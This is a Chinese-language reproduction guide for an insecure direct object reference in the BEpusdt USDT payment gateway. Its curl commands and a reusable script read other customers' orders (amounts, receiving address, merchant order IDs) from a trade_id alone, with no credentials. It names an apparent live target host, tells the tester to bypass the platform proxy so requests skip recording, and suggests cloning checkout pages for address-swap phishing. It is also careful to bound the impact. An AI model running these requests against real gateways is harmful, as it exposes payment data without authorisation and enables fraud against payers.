# BEpusdt `POST /api/v1/pay/info` 仅凭 trade_id 零凭据读取他人订单（IDOR）

## 适用产品 / 指纹

- 产品：BEpusdt（v03413/BEpusdt，Go + Gin 的 USDT 收款网关），同族 forks 亦可能沿用同一路由与模型层。
- 指纹速判：
  - `GET /pay/checkout/<任意不存在 id>` → 纯文本 `order not found`（约 15B）。
  - `POST /api/v1/pay/info` 任意 body → HTTP 恒 200，业务错误码写在 body：`{"message":"order not found","status_code":400}`。
  - 收款台页面 `/pay/checkout/{trade_id}` 的金额/地址节点均为占位，数据由前端 JS 调 `pay/info` 异步拉取。
- 组件源码可公开获取（GitHub `v03413/BEpusdt`），建议拉 main 分支离线核对路由与模型层。

## 前置条件

1. `https://<CASHIER_HOST>`（通常为 `bepusdt.<主域>`）443 可达。
2. 无需任何账号 / Cookie / Authorization / 商户密钥 / 签名。
3. 已知一个真实 `trade_id`：18 位 base62 随机串（go-nanoid，`GenerateTradeId` → `nid.Generate("0-9a-zA-Z",18)`）。
4. **curl 必须 `--noproxy '*'` 直连**。该类域名通常不进平台代理录制，走代理会被边缘改写/截断，是最常见的假阴性来源。

## 步骤 1：建立阴性基线（先校准错误语义）

```bash
curl -sk -m 15 --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"trade_id":"AAAAAAAAAAAAAAAAAA"}' \
  "https://<CASHIER_HOST>/api/v1/pay/info"
# → HTTP/1.1 200
# {"message":"order not found","status_code":400}
```

判读要点：
- **不能用 HTTP 状态码判断命中**，业务 400 恒包在 HTTP 200 的 body 里。
- 空体与数组形态可用于识别 Go/Gin 绑定层：
  - 空体 → `参数错误：Key: 'infoReq.TradeID' Error:Field validation for 'TradeID' failed on the 'required' tag`
  - 数组 → `json: cannot unmarshal array into Go struct field infoReq.trade_id of type string`

## 步骤 2：确认 trade_id 真实存在（收银台可达）

```bash
curl -sk -m 15 --noproxy '*' -o /dev/null -w '%{http_code}:%{size_download}\n' \
  "https://<CASHIER_HOST>/pay/checkout/<TRADE_ID>"
# 命中：200:<约 18KB>
curl -sk -m 15 --noproxy '*' "https://<CASHIER_HOST>/pay/checkout/ZZZZZZZZZZZZZZZZZZ"
# 不存在：order not found（15B）
```

该 HTML 中 `<span id="orderMoneyS">--</span>`、`address-card` 等节点均为占位，**无 SSR 订单数据**，页面数据唯一来源是 `pay/info`。

## 步骤 3：零凭据读取订单（核心证明）

```bash
curl -sk -m 15 --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -X POST -H 'Content-Type: application/json' \
  -d '{"trade_id":"<TRADE_ID>"}' \
  "https://<CASHIER_HOST>/api/v1/pay/info"
```

命中响应结构（示例，值为占位）：

```json
{"data":{
  "actual_amount":"<应付加密货币金额>",
  "created_at":<unix秒>,
  "expired_at":<unix秒>,
  "fiat":"CNY",
  "money":"<法币金额>",
  "name":"<商品名>",
  "network":{"alias":"USDT・BEP20","name":"Bsc","crypto":"USDT","network":"bsc"},
  "order_id":"<商户订单号>",
  "redirect_url":"https://<MERCHANT_HOST>/order/<ORDER_ID>",
  "reselect":false,
  "status":3,
  "token":"<BSC 收款地址>",
  "trade_id":"<TRADE_ID>",
  "trade_type":"usdt.bep20",
  "trade_url":"https://bscscan.com/tx/<TRADE_ID>"
},"message":"success","status_code":200}
```

字段语义：`money` = 法币应收，`actual_amount` = 加密货币应付，`token` = 收款地址，`status` = 订单状态（1 待支付 / 3 可能为已过期或已完成，以站点枚举为准），`order_id` 可拼出商户侧订单详情页。

## 步骤 4：证明「跨客户端」而非读到自己的数据（必做）

- 订单由**另一独立会话/另一邮箱**建立，读取请求不带任何 Cookie、Authorization、本地状态。
- 再换一组客户端特征读同一 `trade_id`：

```bash
curl -sk --noproxy '*' \
  -A 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15' \
  -H 'Accept-Language: en-US,en;q=0.9' \
  -X POST -H 'Content-Type: application/json' \
  -d '{"trade_id":"<TRADE_ID>"}' \
  "https://<CASHIER_HOST>/api/v1/pay/info"
```

若返回金额/地址/状态与首读完全一致 → 服务端未把订单绑定到客户端指纹或会话，IDOR 成立。

## 源码级成因（BEpusdt main，核对后可解释一切行为）

- `app/router/epusdt.go`：`payGrp.POST("/info", epHdr.Info)`，**`/api/v1/pay` 路由组未挂 `SignVerify`**（签名中间件只挂在 `/api/v1/order` 组）。
- `app/handler/epusdt/epusdt.go`：`Info()` → `loadPayOrder(ctx, req.TradeID)` → `model.GetTradeOrder(tradeID)`。
- `app/model/order.go:344`：`GetTradeOrder` 为 `Db.Where("trade_id = ?", tradeId).Limit(1).Find(&order)` —— **单条件查询，无商户/会话/归属维度**。
- `app/model/order.go:126-131`：`FingerprintBound()` 返回 `ClientFingerprint != ""`；`MatchFingerprint` 在未绑定时 `return true` —— 本站订单 `client_fingerprint` 为空，指纹校验形同虚设。
- 同链路 `GET/POST /api/v1/pay/methods`、`/api/v1/pay/update-order` 同样走 `loadPayOrder`，同样不校验归属；仅因订单 `api_type=epusdt` 固定 `trade_type` 才拒绝重选网络。

## 参数形态矩阵（用于划定利用边界，已证否）

对 `trade_id` 依次尝试：尾部空格、前导空格、尾部 `%`、前缀 `E1xFGQu8%` 模糊、用 `order_id` 顶替、全小写 —— 全部 `{"message":"order not found","status_code":400}`。结论：无 SQL 注入、无 LIKE/模糊匹配、无大小写/编码归一化绕过；**只能精确命中已存在的 trade_id**。

## 枚举可行性（不夸大）

- `trade_id` = go-nanoid 18 位 base62，空间 `62^18 ≈ 2.1e32`，无时间/自增成分，**不可枚举**。
- 存在性判定：`GET /pay/checkout/{id}` 200/18KB vs `order not found`/15B。
- `trade_id` 的实际外泄面：收银台 URL 分享、Referer、浏览器历史、商户 `redirect_url` 里的订单跳转链、客服/工单截图。

## 影响边界（必须如实表述）

- 响应固定字段集**不含** `buyer_email`、`delivery`、`delivery_text`，因此本接口本身**读不到用户库与兑换凭证库**。
- 单次只能读一条已知 ID 的记录，不构成批量导出。
- 对资金链路的价值：形成「金额—汇率—收款地址」三元组，可用于对账差异判断；配合匿名可渲染的收银台可原样复制收款页做「替换地址」钓鱼。
- 链上旁证：实测该 `token` 地址在 BSC 主网零流水（`eth_getBalance=0x0`、`eth_getTransactionCount=0x0`、USDT `balanceOf=0`、`eth_getCode=0x`，公共 RPC bsc-dataseed），说明该环境收款地址当时未实际使用；不要据此推断真实资金规模。

## 失败排查清单

| 现象 | 原因 |
|---|---|
| 返回代理错误页 / 空 body / TLS 断 | 走了平台代理，必须 `--noproxy '*'` |
| 一直 `order not found` | trade_id 抄错（大小写敏感、18 位）、或订单已过期被清理 |
| 用 HTTP 200 当作命中 | 该接口 HTTP 恒 200，必须看 body 的 `status_code` 与 `data` |
| 打到 `getgpt.homes` 主站而非 `bepusdt.<domain>` | 收银台是独立子域，主站无该路由（404/HTML） |
| 想批量枚举 | 不可行（62^18），只能凭已泄露 trade_id 逐条读 |

## 复用脚本骨架

```bash
H='https://bepusdt.<domain>'
TID='<18位trade_id>'
# 0) 阴性基线
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"trade_id":"AAAAAAAAAAAAAAAAAA"}' "$H/api/v1/pay/info"
# 1) 存在性
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}:%{size_download}\n' "$H/pay/checkout/$TID"
# 2) 零凭据读单
curl -sk --noproxy '*' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0' \
  -X POST -H 'Content-Type: application/json' -d "{\"trade_id\":\"$TID\"}" "$H/api/v1/pay/info" | tee out.json
# 3) 判据：out.json 内 status_code==200 且 data.token/data.actual_amount 有值
```